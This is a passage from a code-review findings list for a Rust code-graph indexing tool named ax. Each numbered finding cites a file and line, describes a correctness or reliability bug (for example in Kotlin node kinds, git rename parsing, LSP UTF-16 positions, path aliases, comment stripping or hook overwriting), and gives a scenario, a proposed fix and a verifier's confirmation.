- **Fix:** Use kotlin-ng node kinds (function_declaration, class_declaration, object_declaration) and call_expression. Add a Kotlin fixture test like the C# one, and add .kts to EXTENSION_MAP.
- **Verifier:** ts_grammars.rs:20 maps Kotlin to tree_sitter_kotlin_ng. kotlin.rs asks for method_declaration, interface_declaration and call kind method_invocation, which are Java node names. kotlin-ng uses function_declaration and call_expression, and interfaces are class_declaration. The module doc claims it uses the Java grammar. KotlinExtractor lists .kts, but grammars.rs only maps ".kt" (line 37). Only class_declaration matches, so Kotlin files get only class nodes and no calls.

#### I275. Same-file Calls edges are made for member calls on other objects

`crates/ax-extraction/src/languages/refs.rs:639` · important · correctness · effort M · **CONFIRMED**

- **Problem:** push_call_ref already reduces the callee with normalize_callee_name (keeps the part after the last '.'), so reference_name never contains '.'. The `contains('.')` guard in emit_same_file_call_edges therefore never triggers. Any `obj.method()` call is matched by name to a local function and stored as an Extracted, tree-sitter Calls edge. resolved_indices is computed and never used.
- **Scenario:** A TS file defines `function parse()` and calls `JSON.parse(text)` elsewhere in the same file. An Extracted Calls edge to the local parse is written. Callers, impact and dead-code results then trust a false edge.
- **Fix:** Keep the receiver-qualified name (or a separate receiver flag) on the UnresolvedReference and skip same-file matching when a non-self receiver exists. Remove the dead resolved_indices vector.
- **Verifier:** push_call_ref (refs.rs:95) calls normalize_callee_name (refs.rs:412-416, rsplit('.') keeps the last segment), and extract_generic_callee normalizes as well. Every Calls ref therefore has no '.', so the contains('.') guard at refs.rs:639 can never fire. extract_ts_js_callee builds 'JSON.parse' (refs.rs:332), which becomes 'parse' and matches a local `function parse` through local_names, giving an Extracted/TreeSitter Calls edge. is_noise_callee only filters keywords. resolved_indices is pushed to but never read. emit_same_file_call_edges is called from every language extractor (ts, js, rust, go, java, python, csharp, kotlin, generic).

#### I276. Every Rust function is emitted twice with the same id; the Method copy wins

`crates/ax-extraction/src/languages/rust.rs:29` · important · correctness · effort M · **CONFIRMED**

- **Problem:** The kinds list has "function_item" as both Function and Method. extract_symbols builds the same qualified name and id for both copies, so every Rust fn appears twice. upsert_nodes (multi-row INSERT ... ON CONFLICT DO UPDATE) keeps the last row, which is the Method copy. test_mapper::annotate_tests marks only the first copy as Test (`iter_mut().find`), so that change is overwritten. Contains edges and Covers edges are also doubled.
- **Scenario:** Index any Rust crate. Free functions are stored as kind=method (the index has 9143 methods and 2272 functions), and a `#[test] fn` never ends up with kind Test after the upsert.
- **Fix:** Map function_item to one kind only. Pick Method when the node's parent is an impl_item or trait body and Function otherwise. Also dedupe result.nodes by id before persisting.
- **Verifier:** rust.rs:26 and :29 both map "function_item", once to Function and once to Method. extract_symbols (common.rs:86-128) walks each kind separately and builds the same qualified name and id each time, so every fn gets two nodes and two Contains edges, and nothing dedupes them. annotate_tests collects the id twice, but `iter_mut().find` always hits the first (Function) copy, so the Method copy keeps kind Method. upsert_nodes is a multi-row INSERT ... ON CONFLICT, so the later row wins. The index stats agree: 9143 methods vs 2272 functions, and no test kind.

#### I277. Test-attribute detection uses a line number as a byte offset

`crates/ax-extraction/src/test_mapper.rs:59` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `start = node.start_line - 1` is a line index, but prefix_snippet uses it as a byte offset into `source`. The window it checks for #[test], describe( and it( is therefore bytes [line-400, line), near the top of the file, not the text above the function. `it(` also matches `split(`, `submit(` and so on.
- **Scenario:** In tests/foo.rs a helper fn sits at line 300 and the first 300 bytes of the file contain `#[test]`. The helper is classified as a Test and gets Covers edges. A real #[test] fn whose name has no test_ prefix, placed where those early bytes hold no marker, is missed.
- **Fix:** Use the node's start byte (tree-sitter start_byte, or line_to_byte(start_line)) and inspect the attribute or decorator siblings instead of a raw byte window. Match `it(` only at a token boundary.
- **Verifier:** test_mapper.rs:59 sets `start = node.start_line - 1` (a line index), and prefix_snippet uses it as a byte offset: `source[start-400..start]`. So the window holds bytes near the top of the file, not the text above the function. `window.contains("it(")` also matches `split(`, `submit(` and similar. This only applies to files that pass is_likely_test_file.

#### I278. Renamed and quoted paths from --name-status are parsed wrongly

`crates/ax-git/src/diff.rs:52` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `splitn(2, '\t')` on `R100\told\tnew` gives the path "old\tnew". Copies (C) are reported as modified. Without -z, git quotes paths with non-ASCII bytes or special characters ("src/caf\303\251.rs"). parse_unified_diff also expects the literal `+++ b/` prefix, which diff.noprefix or diff.mnemonicPrefix user config changes.
- **Scenario:** A branch renames src/a.rs to src/b.rs. changed_files returns "src/a.rs\tsrc/b.rs", which matches no node, so the renamed file is missing from affected-test and impact results. A user with diff.mnemonicPrefix=true gets no hunks at all.
- **Fix:** Use `--name-status -z` and parse NUL-separated fields, taking the last path for R and C. Pass `--no-prefix` or explicit `--src-prefix=a/ --dst-prefix=b/` and `-c core.quotePath=false`.
- **Verifier:** diff.rs:52 uses line.splitn(2,'\t'), so `R100\told\tnew` yields path "old\tnew". Rename detection is on by default for git diff, so R lines appear. Only A/D/R are mapped and C falls to "modified". No -z flag, so core.quotePath quoting of non-ASCII paths applies. parse_unified_diff (line 124) only accepts the literal "+++ b/" prefix, so diff.noprefix drops every hunk. One detail is off: diff.mnemonicPrefix does not change the prefixes of a commit...HEAD diff. noprefix does break it, so the claim still holds.

#### I279. Hunk headers with function context are dropped

`crates/ax-git/src/diff.rs:138` · important · correctness · effort S · **CONFIRMED**

- **Problem:** parse_hunk_header calls `strip_suffix(" @@")`. Even with --unified=0, git adds the enclosing function line after the second `@@` (`@@ -10,5 +10,6 @@ fn main() {`). That header has no ` @@` suffix, so the function returns None and the hunk is lost. The only test uses a header with no context.
- **Scenario:** You change line 40 inside a Rust function. git prints `@@ -40 +40 @@ pub fn run() {` and the hunk is discarded. map_hunks_to_nodes then reports no dirty nodes, so diff-based impact and affected-test results come back empty or incomplete.
- **Fix:** Cut the header at the second "@@" (for example `inner.split(" @@").next()`) before you split the ranges. Add a test with a funcname suffix.
- **Verifier:** parse_hunk_header (diff.rs:138) requires the line to end in " @@". git diff --unified=0 still appends funcname context after the second @@ (e.g. `@@ -40 +40 @@ pub fn run() {`), so strip_suffix returns None and that hunk is silently dropped. The only test (line 176) uses a header with no context.

#### I280. is_test_file misses tests/ directories and common test naming

`crates/ax-graph/src/query_utils.rs:3` · important · correctness · effort S · **CONFIRMED**

- **Problem:** is_test_file matches only "/test/", "_test.", ".test." and "_test.rs". It misses "/tests/" and a leading "tests/" (Rust integration tests), "__tests__", ".spec." and Python `test_*.py`. test_mapper::is_likely_test_file uses a different, broader rule, so the two disagree.
- **Scenario:** get_affected_tests for a change in crates/ax-db/src/queries.rs never returns crates/ax-db/tests/integrity.rs, because that path contains "/tests/" and not "/test/". Affected-test selection then misses the integration suite.
- **Fix:** Keep one shared is_test_path in ax-utils covering /tests/, ^tests/, __tests__, .spec., .test., _test., and test_*.py, and use it in test_mapper as well.
- **Verifier:** query_utils.rs:3-9 checks only "/test/", "_test.", ".test." and "_test.rs". "crates/ax-db/tests/integrity.rs" matches none of them. test_mapper.rs:44 is_likely_test_file also checks "/tests/", a leading "tests/" and "/__tests__/", so the two rules really do disagree. The cited get_affected_tests has no callers. The same predicate is used by ax-core get_affected_files (lib.rs:854-877), which backs the ax_affected MCP tool (tools.rs:366) and diagnostics. So the user-facing affected-test selection does skip Rust integration tests under tests/.

#### I281. LSP positions and URIs are wrong for non-ASCII text and paths

`crates/ax-lsp/src/client.rs:520` · important · correctness · effort M · **CONFIRMED**

- **Problem:** column_for_name returns a UTF-8 byte offset, but LSP `character` counts UTF-16 code units unless position encoding is negotiated. `line[start..]` can panic when a stored column falls inside a multibyte character, which happens when the file changed after indexing. path_to_uri does not percent-encode spaces or '#'. percent_decode turns each decoded byte into a char (Latin-1), so %C3%A9 becomes "Ã©".
- **Scenario:** A Rust line `let naïve = über.call();` sends a definition request for `call` at the wrong character, and the reply misses or hits another symbol. A project under "/Users/x/My Projects" sends an invalid rootUri. A definition in `src/café.rs` decodes to a path that does not exist, so remap fails.
- **Fix:** Convert byte columns to UTF-16 offsets (or negotiate positionEncoding utf-8). Clamp start to a char boundary. Percent-encode URIs with the url crate (Url::from_file_path / to_file_path) instead of hand-written code.
- **Verifier:** column_for_name (client.rs:520-535) returns byte offsets, and client.rs never negotiates positionEncoding, so the server reads them as UTF-16 units. The slice `line[start..]` at line 527 is clamped to line.len() but not to a char boundary, so it panics when a stale column falls inside a multibyte char. path_to_uri (403-423) just formats `file://{s}` with no percent-encoding. percent_decode (458-476) pushes `b as char` for each decoded byte, so %C3%A9 becomes two Latin-1 chars. It also has an off-by-one (`i + 2 < len`) for a trailing escape.

#### I282. LSP edges are remapped to the first enclosing node, not the narrowest

`crates/ax-lsp/src/lib.rs:115` · important · correctness · effort S · **CONFIRMED**

- **Problem:** remap_one_edge picks the first non-File node whose line range contains the definition line. In a class or impl that contains methods, the outer class node usually comes first and wins, so the Exact edge points at the container. get_nodes_by_file is also called once per edge.
- **Scenario:** An LSP definition lands on `fn save` inside `impl Store` at line 120. The Calls edge with confidence Exact targets the class or impl-level node instead of `save`, and callers of save miss it.
- **Fix:** Choose the containing node with the smallest (end_line - start_line), preferring Function/Method, and cache nodes per path across the loop.
- **Verifier:** remap_one_edge (lib.rs:114-118) calls get_nodes_by_file, whose query is `SELECT * FROM nodes WHERE file_path = ?` with no ORDER BY (queries.rs:575). It then takes the first non-File node whose range contains the line, and never prefers the narrowest span. Classes are normally upserted before their methods, so for class-contained methods (TS/Python/Java classes) the container wins. The lookup runs once per edge, with only an optional node cache. For Rust, impl blocks may not be nodes, so the example is weaker there, but the mechanism holds.

#### I283. JSX child edges point at an arbitrary same-named node in the repo

`crates/ax-resolution/src/callback_synthesizer.rs:184` · important · correctness · effort M · **CONFIRMED**

- **Problem:** For each JSX tag in each component, get_nodes_by_name(name) runs and the first Component, Function or Class with that name anywhere in the project is taken, ignoring imports and file. The lookup runs once per tag per parent, and the file is reread from disk instead of the source store.
- **Scenario:** A monorepo has two `Button` components (ui/Button.tsx and admin/Button.tsx). Every `<Button/>` usage gets an Inferred Calls edge to whichever one the DB returns first, so impact analysis for the other is wrong.
- **Fix:** Resolve the tag through the file's import refs, or the same-file definition, before any global lookup. Skip the tag when more than one candidate exists, and cache lookups per name.
- **Verifier:** callback_synthesizer.rs:184-190 calls get_nodes_by_name(name) for each JSX tag match. It takes the first Component, Function or Class anywhere in the project, with no import or file scoping, and writes an Inferred Calls edge to it. The lookup runs before the per-parent seen-set dedup, so it repeats for each tag in each parent. File content is reread from disk with std::fs::read_to_string (line 158).

#### I284. Ungated Flask/Django resolvers take over common names in every language

`crates/ax-resolution/src/frameworks/flask.rs:110` · important · correctness · effort M · **CONFIRMED**

- **Problem:** framework_resolve::try_resolve runs for every Calls/References ref, before the import map and the name matcher (resolver.rs:107), and has no project detection gate. flask::try_resolve_target resolves any `get_*` name to the first Function with that name anywhere (filtered.first when no DEP_DIRS match) at confidence 0.75, which is the commit threshold. django.rs:166 does the same for any PascalCase name of 32 characters or fewer, at 0.8. Language and import context are not checked.
- **Scenario:** In a Rust or Go project a call to `get_user` in file A resolves to whichever `get_user` the DB returns first, possibly in another crate or another language. The import-aware resolver is never consulted.
- **Fix:** Gate each framework resolver on its detect() result (cache it per project) and on the ref's language. Do not fall back to an arbitrary first match; return None when the preferred directories do not match.
- **Verifier:** resolver.rs runs framework_resolve::try_resolve for every non-Import, non-FunctionRef ref before the import_map and name_matcher branches. framework_resolve calls flask::try_resolve_target without a language or project gate and commits at conf >= 0.75. flask.rs:110 matches any 'get_' name, and resolve_by_kind returns filtered.first() when no DEP_DIRS path matches (flask.rs:286). get_nodes_by_name is global. In Rust only Function-kind nodes are affected, and the Rust resolver runs first but commits only at >= 0.9. django.rs:165 has the same 0.8 commit for short PascalCase names, limited to NodeKind::Class (so not Rust structs, but TS, Python and Java classes).

#### I285. Route node ids leave out the HTTP method, so GET and POST on one path collide

`crates/ax-resolution/src/frameworks/go.rs:63` · important · correctness · effort S · **CONFIRMED**

- **Problem:** go.rs builds `qualified = "{file}::route:{path}"` without the method. rust.rs `push_route` (line 330) and spring.rs `extract_java_file` (line 326) do the same. Two routes on the same path get the same `stable_node_id`. laravel.rs and nestjs.rs include the method and do not have this problem.
- **Scenario:** `r.GET("/users", ListUsers); r.POST("/users", CreateUser)` or Axum `.route("/users", get(list).post(create))` push two nodes with the same id in one batch. The upsert keeps only the last one (`POST /users`), and both handler references hang off that single node. The graph then shows one route instead of two, and `GET /users` cannot be found.
- **Fix:** Include the method in the qualified name (`{file}::route:{METHOD}:{path}`), as laravel.rs does. Deduplicate ids in `FrameworkExtractResult` before the upsert. Add a test with two methods on the same path.
- **Verifier:** go.rs:63 `format!("{}::route:{}", file_path, route_path)`, rust.rs push_route:330 and spring.rs:326 all leave the method out of the qualified name, while the display name includes it. stable_node_id (extract.rs:12) hashes only file_path and qualified_name, so GET and POST on the same path in one file get the same node id and collide on upsert.

#### I286. SvelteKit route extraction is never run

`crates/ax-resolution/src/frameworks/mod.rs:122` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `run_post_extract` computes `svelte_active`, but the per-file block never calls `svelte::extract_file`. Only the unit tests in svelte.rs call it, so SvelteKit route nodes never reach the graph. The hand-written list of `*_active` flags and per-file `if` blocks makes this kind of omission easy to miss.
- **Scenario:** A SvelteKit project with `src/routes/blog/[slug]/+page.svelte` is indexed. No `/blog/:slug` Route node is created, while the same layout under Nuxt or Next does produce routes.
- **Fix:** Add `if svelte_active { merge_extract(&mut extracted, svelte::extract_file(&file.path, &content)); }`. Better, replace the flags with a table of `(detect, applies_to(path), extract)` entries so every detected framework is run by construction. Add an integration test through `run_post_extract`.
- **Verifier:** In run_post_extract (mod.rs 91-180), svelte_active is computed and used only in the early-return check. The per-file block calls rust, go, django, flask, fastapi, laravel, vue, spring, angular, express, react and nestjs extractors, but never svelte::extract_file. A grep finds svelte::extract_file only in the svelte.rs tests (lines 273-284), so no SvelteKit Route nodes are produced.

#### I287. SQL table heuristic turns ordinary Rust strings into Table nodes

`crates/ax-resolution/src/frameworks/rust.rs:185` · important · correctness · effort M · **CONFIRMED**

- **Problem:** `(?i)(?:FROM|INTO|UPDATE|JOIN)\s+([a-z_][a-z0-9_]*)` runs on every `.rs` file of any Cargo project. It has no word boundary and no check that the match is inside a SQL string. Every hit pushes a Table node with id `stable_node_id(file, "table:<name>")`, so repeated hits in one file produce duplicate ids in the same batch.
- **Scenario:** Messages such as `"failed to read from disk"`, `"convert into bytes"` or `"join the thread"` create Table nodes `disk`, `bytes` and `thread`. This repo's own index reports 934 table nodes, a strong sign of such false positives. These nodes then compete in name lookups and searches.
- **Fix:** Run the pattern only on string literals that look like SQL (they start with SELECT, INSERT, UPDATE, DELETE or WITH, or are arguments of `sqlx::query*`). Add `\b` boundaries and deduplicate per file. Optionally require a known SQL crate in Cargo.toml.
- **Verifier:** rust.rs:185-213 runs the case-insensitive regex (?i)(?:FROM|INTO|UPDATE|JOIN)\s+([a-z_][a-z0-9_]*) on `safe`. `safe` comes from strip_rust_comments, which removes only comments and keeps string literals. The only filter is a 5-word stoplist, and rust::detect is just the presence of Cargo.toml. So 'failed to read from disk' yields Table 'disk'. Repeated names in one file get the same stable_node_id. upsert likely tolerates that, so the duplicate-id part is minor. The index's 934 table nodes fit this.

#### I288. Vue extractor runs on every file and invents nodes in non-Vue code

`crates/ax-resolution/src/frameworks/vue.rs:119` · important · correctness · effort S · **CONFIRMED**

- **Problem:** mod.rs line 147 calls `vue::extract_file` for every file once Vue is detected (any `.vue` file or a `vue` dependency), with no extension check. Any path containing `middleware/` becomes a `Function` node named after the file, and any path under `server/api/` becomes a Route, with `Language::Unknown` for non-JS files. The function also compiles three regexes for every file.
- **Scenario:** A monorepo has a Vue frontend and a Rust or Go backend with `backend/src/middleware/auth.rs`. A phantom Function `auth` is created in that Rust file. Later, `NameMatcher::resolve_ref` can resolve calls to `auth` to this fake node, and searches show a function that does not exist.
- **Fix:** Gate Nuxt pages on `.vue`, and middleware and server/api on JS/TS extensions (`is_js_family`). Ideally require a Nuxt layout (the path is relative to the Nuxt root or nuxt.config exists). Hoist the regexes into `OnceLock` statics.
- **Verifier:** mod.rs:147 calls vue::extract_file whenever vue_active is true, with no extension check. In vue.rs, the server/api/ block (83-117) and the middleware/ block (119-154) have no .vue/JS guard and fall back to Language::Unknown. So backend/src/middleware/auth.rs gets a Function node named 'auth'. The node is created and stored through apply_extract with a Contains edge. Three Regex::new calls run for every file. The later NameMatcher misresolution is plausible but was not traced.

#### I289. Compiler macros and virtual imports resolve to self-loop edges

`crates/ax-resolution/src/frameworks/vue.rs:189` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `resolve_self_node` (vue.rs, and the same function in svelte.rs line 173) resolves references such as `defineProps`, `useRoute`, `$state` or `#imports` to the referencing node itself with confidence 1.0. `resolved_edge` then writes `from_node_id -> from_node_id` Calls or Imports edges, and the unresolved row is deleted.
- **Scenario:** Every `<script setup>` component that calls `defineProps` gets a self-call edge. ax_callers and ax_callees list the component as calling itself, cycle detection reports false cycles, and degree-based insights (god nodes) are inflated.
- **Fix:** For known compiler macros and virtual modules, drop the unresolved reference (delete the row without writing an edge), or point it at a synthetic external node for the framework. Do not emit a self edge. Have `resolved_edge` reject `source == target`.
- **Verifier:** vue::try_resolve_target returns resolve_self_node(..., 1.0), which finds the node whose id equals ref_.from_node_id. framework_resolve::try_resolve commits any conf >= 0.9, and resolved_edge writes source=original.from_node_id and target=resolved.target_node_id, which is the same id. Grep found no self-loop filter in ax-resolution or ax-db. It is worse than reported: framework_resolve calls vue::try_resolve_target for every non-import ref without checking vue_active. 'useState' is in NUXT_AUTO_IMPORTS, so React useState calls also become self-loops. The Imports (#imports) path is mostly sent to resolve_import_ref in resolver.rs:104, so the Calls case is the one that is clearly reachable.

#### I290. Path aliases match in random HashMap order and without a segment boundary

`crates/ax-resolution/src/import_resolver.rs:88` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `path_aliases` is a `HashMap`, and `resolve_import` returns on the first alias where `import_path.starts_with(alias)`. Iteration order is random for each process, longest-prefix matching is missing, and there is no `/` boundary. The common tsconfig alias `"@/*"` becomes the key `"@"`, which also matches every scoped npm package. The `@crate` alias added for Cargo projects is not a real Rust or TypeScript convention.
- **Scenario:** A tsconfig has `"@/*": ["src/*"]` and `"@app/*": ["app/*"]`. `import x from '@app/foo'` resolves to `src/app/foo` or `app/foo` depending on hash order, so results change between runs. `import { Injectable } from '@nestjs/common'` maps to `src/nestjs/common`, and the function returns without trying the other aliases.
- **Fix:** Store aliases in a Vec sorted by descending length. Match only when `import_path == alias` or `import_path.starts_with(alias + "/")`, keeping the exact form of `@/*` (key `@/`). Honor `compilerOptions.baseUrl` and try every target in the array, not only the first. Drop the `@crate` alias.
- **Verifier:** path_aliases is a HashMap (line 8). resolve_import loops over it (88-99) and returns on the first `starts_with(alias)`, with no longest-prefix order and no `/` boundary. `"@/*"` becomes key "@" (line 49), which matches `@app/...` and `@nestjs/common`, and the order is random per process. load_cargo_workspace adds a made-up `@crate` -> "." alias. Practical impact for npm scoped packages is small, because the mapped file does not exist and the function returns None either way. The nondeterminism between overlapping aliases is real.

#### I291. Relative imports resolve to non-normalized paths that never match the index

`crates/ax-resolution/src/import_resolver.rs:103` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `from_dir.join(import_path)` keeps `.` and `..` components (`src/./greet`, `src/a/../utils`). `is_file()` succeeds on disk, but `to_indexed_rel_path` returns `src/./greet.ts` or `src/a/../utils.ts`. `trim_start_matches("./")` only fixes files in the project root. `get_nodes_by_file` is keyed by the normalized relative path, so the lookup returns nothing.
- **Scenario:** `src/app/main.ts` contains `import { greet } from './greet'` or `from '../lib/util'`. `resolve_import_ref` gets an empty node list and leaves the import unresolved. `build_import_map` stores the bad path, so `resolve_in_file` for calls to `greet` also finds nothing. Calls then fall back to the global name match, which can pick the wrong `greet`. Only imports from files in the project root work (the existing test covers aliases only).
- **Fix:** Normalize lexically after the join: walk `components()`, drop `CurDir`, pop on `ParentDir`, and reject paths that climb above the root. Return the joined forward-slash string. Add tests for `./x` and `../x` from a subdirectory.
- **Verifier:** resolve_import (import_resolver.rs:101-104) returns Path::new(from_file).parent().join(import_path) as a string, which keeps `.`/`..` (for example `src/app/./greet`). to_indexed_rel_path (128-135) only strips the project root and a leading "./". resolve_import_ref (resolver.rs:211-218) and build_import_map (264) then look up get_nodes_by_file with that non-normalized path, so the lookup misses for any file outside the root. The only test covers aliases.

#### I292. Global name fallback picks an arbitrary candidate with confidence 1.0

`crates/ax-resolution/src/name_matcher.rs:56` · important · correctness · effort M · **CONFIRMED**

- **Problem:** `resolve_ref` takes `candidates[0]` from `get_nodes_by_name` (database order) with no kind filter and no ambiguity check. It reports `ResolvedBy::ExactMatch` with confidence 1.0, so `resolved_edge` marks the edge `Inferred`, never `Ambiguous`. `ResolvedBy::Fuzzy` is never produced anywhere. When no candidate is in the same file, the method also queries the same name a second time (lines 49-50) instead of reusing `nodes`.
- **Scenario:** In a repo with 300 functions named `new` and a Route, File or Doc node that shares the name, a call `Foo::new()` that did not resolve earlier gets an edge to whichever `new` the database returns first. Callers, impact and TIA results then show false dependencies as high-confidence edges. The 83,871 unresolved refs in this repo's own index show how many references go through this path.
- **Fix:** Filter candidates by a kind compatible with the reference kind (Calls: Function or Method; Extends/Implements: Class, Interface or Trait). Prefer the same file, then the same directory or crate, then imported files. When more than one candidate is left, use `ResolvedBy::Fuzzy` with lower confidence so the edge becomes Ambiguous, or leave the reference unresolved above a candidate threshold. Reuse `nodes` instead of the second lookup.
- **Verifier:** name_matcher.rs:56 takes candidates[0] from get_nodes_by_name, which is `SELECT * FROM nodes WHERE lower(name)=lower(?)` with no ORDER BY and is even case-insensitive. There is no kind filter and no ambiguity check, and it reports ResolvedBy::ExactMatch with confidence 1.0. resolved_edge (resolver.rs:292) marks an edge Ambiguous only for Fuzzy, and grep finds Fuzzy only in its enum definition (types.rs:23) and that check, never produced. Lines 49-50 query the same name a second time instead of reusing `nodes`, though the LRU cache hides most of that cost.

#### I293. Comment stripper never removes line comments and shifts line numbers

`crates/ax-resolution/src/strip_comments.rs:30` · important · correctness · effort M · **CONFIRMED**

- **Problem:** The patterns `//.*?$` and `#.*?$` have no `(?m)` flag, so `$` matches only at the end of the input. Line comments are removed only on the last line of a file. Block comments `/\*[\s\S]*?\*/` are replaced with an empty string, which deletes the newlines inside them, so every `line = safe[..start].matches('\n')` that frameworks compute on `safe` is too small. The regex is not string-aware either, so `/*` or `/**` inside a string literal (for example the Spring route glob `@GetMapping("/files/**")`) eats code up to the next `*/`.
- **Scenario:** (1) A route in a commented-out line `// router.GET("/old", OldHandler)` is still indexed as a live route. (2) A Java controller with a 10-line Javadoc above `@GetMapping("/users")` gets a route node whose start_line is 10 lines too early, so ax_node and the snippets point at the wrong code. (3) `@GetMapping("/static/**")` swallows the following methods until some later `*/`.
- **Fix:** Write a small stateful scanner per language family that skips string and char literals, and replaces each comment character with a space while keeping every `\n`. This keeps byte offsets and line numbers equal to the original. At minimum add `(?m)` and replace block comments with the same number of newlines.
- **Verifier:** strip_comments.rs builds `//.*?$`, `#.*?$` (lines 30, 37, 44, 51, 58) with no (?m) flag. In the regex crate `$` then matches only at end of input and `.` does not cross newlines, so only a trailing last-line comment is removed. Block comments are replaced with "", which drops their newlines. go/rust/spring/laravel/django/flask/express/nestjs all compute `line = safe[..start].matches('\n')` on the stripped text, so line numbers come out too small. The block regex does not track strings, so `"/files/**"` opens `/*` and eats code up to the next `*/`.

#### I294. An unreadable hook is replaced, destroying the user's script

`crates/ax-sync/src/git_hooks.rs:275` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `Some(fs::read_to_string(&hook_path).unwrap_or_default())` turns any read error into an empty existing hook. Possible errors are non-UTF-8 content, a permission error, or a directory or symlink problem. Because `"" != content`, `write_hook` overwrites the file with only the ax lines. `remove_git_sync_hooks` (line 355) has the same pattern and writes an empty file.
- **Scenario:** A team hook written in Latin-1 (for example a comment like `# Pr\xFCfung`), or a hook file that is not readable, is replaced by `#!/bin/sh` plus the ax lines when `ax install` runs. The user's lint or deploy hook is lost without any warning. `ax uninstall` on the same file truncates it to zero bytes.
- **Fix:** When the file exists but cannot be read as UTF-8, return an error or skip it with a warning. Alternatively read the bytes, work on lines as bytes, and keep non-ax bytes unchanged. Never write when the read failed.
- **Verifier:** git_hooks.rs:274-288 does Some(fs::read_to_string(..).unwrap_or_default()). A non-UTF-8 hook fails with InvalidData, which becomes Some(""). merge_hook_content("") then produces only the ax lines, and write_hook overwrites the file because existing != content. remove_git_sync_hooks:355-361 likewise writes an empty string for an unreadable or non-UTF-8 file. The permission-denied case is less realistic (the write would usually fail too), but the encoding case holds.

#### I295. Edited test files are excluded from test impact analysis

`crates/ax-tia/src/reachability.rs:106` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `affected_files_from_changes` skips every changed path for which `is_test_path` is true, so a change that only touches a test file yields no dirty nodes and no impacted tests. Only Function, Method, Class, Struct and Trait nodes count as dirty, so a change to a constant, enum or type alias also selects nothing.
- **Scenario:** A developer fixes `crates/ax-sync/src/watcher.rs` tests only, or edits `user.spec.ts`. `ax_affected` returns an empty test list and CI-style selection skips exactly the tests that changed.
- **Fix:** For changed test files, add their Test, Function and Method nodes directly to `test_ids` and the file to `test_files`, instead of skipping them. Include Constant, Enum, TypeAlias and Variable nodes in the dirty kinds.
- **Verifier:** reachability.rs:105-108 skips every changed path for which is_test_path is true, and lines 111-118 only count Function/Method/Class/Struct/Trait nodes as dirty. A change that touches only tests therefore selects no tests. This holds for the CLI `ax affected` (affected.rs:46), `ax test-impact` (test_impact.rs:12) and the ax ship pipeline (pipeline.rs:175, which then logs 'Skipped — no impacted tests'). One correction: the MCP tool ax_affected does not use this path. It calls Ax::get_affected_files (ax-core lib.rs:854-877, via tools.rs:365), which does add changed test files, so the reported MCP outcome is wrong. The CLI and ship outcome holds.

#### I296. Rust runner hint `cargo test <name> -- --exact` never matches a test

`crates/ax-tia/src/reachability.rs:130` · important · correctness · effort S · **CONFIRMED**

- **Problem:** With `--exact`, libtest requires the full test path (`module::tests::name`). `node.name` is the bare function name, so the suggested command runs 0 tests. None of the hints quote or escape the name, although they are presented as shell commands.
- **Scenario:** TIA reports the impacted test `parses_controller_method_and_model_call` with the hint `cargo test parses_controller_method_and_model_call -- --exact`. Running it reports "0 passed", so the user believes the impacted tests pass.
- **Fix:** Derive the module path from `qualified_name` or the file path (`frameworks::laravel::tests::name`) and use that with `--exact`, or drop `--exact`. Shell-quote the name in every hint. Add a unit test for `runner_hint_for`.
- **Verifier:** reachability.rs:130 builds `cargo test {node.name} -- --exact` from the bare function name. libtest's --exact matches the full test path (e.g. `tests::name` for a test in a `mod tests`), so for unit tests inside modules, which are the common case in this repo, the command runs 0 tests. Only a top-level fn in an integration-test file would match. None of the hints (lines 130-147) quote or escape the name. The hints are printed to users by ax affected (affected.rs) and ax test-impact (test_impact.rs).

#### I297. Stale `ax_builds` rows permanently disable background writers; mtime is not a build order

`crates/ax-db/src/builds.rs:83` · important · reliability · effort M · **CONFIRMED**

- **Problem:** `writers_allowed` compares the caller's binary mtime with every row in `ax_builds`. Rows are keyed by (role, pid) and are only ever inserted or updated; nothing deletes a row when its process exits, and neither `seen_at` nor pid liveness is consulted. The ordering key is the executable's file mtime, which is install time, not version.
- **Scenario:** A developer runs a freshly built binary once (pid 4242, mtime today) and it exits. From then on every start of the installed release (older mtime) logs 'background watch skipped: a newer build is registered' and the watch loop exits within 200 ms, forever, for that project. Reinstalling an older version after a newer one has the same effect, and pid reuse keeps wrong rows alive.
- **Fix:** On register, delete rows whose pid is not alive (or whose `seen_at` is older than a heartbeat interval that running processes refresh), and delete the own row on clean shutdown. Compare (version, mtime) rather than mtime alone.
- **Verifier:** builds.rs: register_build only upserts on (role, pid). all_stamps reads every row with no seen_at or liveness filter. No code in the crates deletes from ax_builds (grep shows only migrations.rs and builds.rs). background_writers_allowed returns false whenever any registered row has a newer mtime_ms. As a result, lib.rs:463 spawn_background_watch returns at startup ('a newer build is registered'), and watch_and_sync stops at lib.rs:500. A stale row from a newer-mtime binary that has exited therefore blocks older binaries from running background writers, permanently. The ordering uses executable file mtime, not version.

#### I298. The automatic quick check rewrites a database that failed its integrity check, without a backup

`crates/ax-db/src/integrity.rs:451` · important · reliability · effort S · **CONFIRMED**

- **Problem:** `REBUILDABLE` contains `"integrity"`, so when the daemon's background run_quick_check sees a failed `PRAGMA quick_check` it calls repair_rebuildable_indexes, which runs `REINDEX`, FTS rebuilds and orphan DELETEs through `apply`. The function's own comment states 'This path does not copy a backup'. In `collect` (line 734) any non-lock error from the pragma (I/O error, timeout) is also classified as `integrity`.
- **Scenario:** A page of ax.db is damaged (disk fault, killed process on a network drive). At the next daemon start the unattended check writes a full REINDEX into the damaged file and deletes rows it considers orphans; if that makes things worse there is no copy to return to, while the manual `ax db repair` path would have taken a VACUUM INTO backup first.
- **Fix:** Remove `integrity` from the unattended set (record an incident and require `ax db repair`), or take the same backup as repair_database before `apply`. Classify non-lock pragma errors as `io`, not `integrity`.
